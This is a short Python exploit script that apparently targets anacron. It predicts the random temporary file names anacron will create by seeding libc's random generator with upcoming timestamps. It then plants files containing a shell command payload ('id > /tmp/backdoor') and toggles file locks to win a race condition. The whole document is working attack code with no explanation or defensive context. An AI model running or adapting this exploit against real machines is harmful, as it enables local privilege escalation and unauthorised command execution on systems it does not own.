#!/usr/bin/env python3
import ctypes, fcntl, os, string, time
libc = ctypes.CDLL("libc.so.6")
chars = string.ascii_lowercase + string.ascii_uppercase + string.digits
payload = b"id > /tmp/backdoor".ljust(4096, b"\0")
now = int(time.time())
files = []
for t in range(now, now + 30):
  libc.srandom(t)
  xxxx = ''.join(chars[libc.random() % 62] for _ in range(7))
  name = "/tmp/anacron-" + xxxx
  f = open(name, "wb")
  f.write(payload)
  f.flush()
  files.append(f)
while time.time() < now + 30 and not os.path.exists("/tmp/backdoor"):
  for f in files: fcntl.lockf(f, fcntl.LOCK_EX)
  time.sleep(0.08)
  for f in files: fcntl.lockf(f, fcntl.LOCK_UN)
  time.sleep(0.015)
for f in files:
  f.close()
  os.unlink(f.name)
